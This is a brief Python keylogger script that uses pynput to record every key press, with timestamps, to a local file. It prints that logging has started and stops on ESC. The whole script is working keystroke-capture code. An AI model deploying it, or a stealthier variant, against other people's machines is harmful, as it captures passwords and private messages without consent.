from pynput import keyboard
import logging

log_file = "keylog.txt"
logging.basicConfig(filename=log_file, level=logging.INFO, format='%(asctime)s - %(message)s')

def on_press(key):
    try:
        if hasattr(key, 'char') and key.char is not None:
            logging.info(f"Key pressed: {key.char}")
        else:
            logging.info(f"Special key pressed: {key}")
    except AttributeError:
        logging.error(f"Error: Special key {key} pressed.")

def on_release(key):
    if key == keyboard.Key.esc:
        print("ESC pressed, stopping keylogger.")
        return False

if __name__ == "__main__":
    print(f"Starting keylogger. Logging to {log_file}. Press ESC to stop.")
    
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()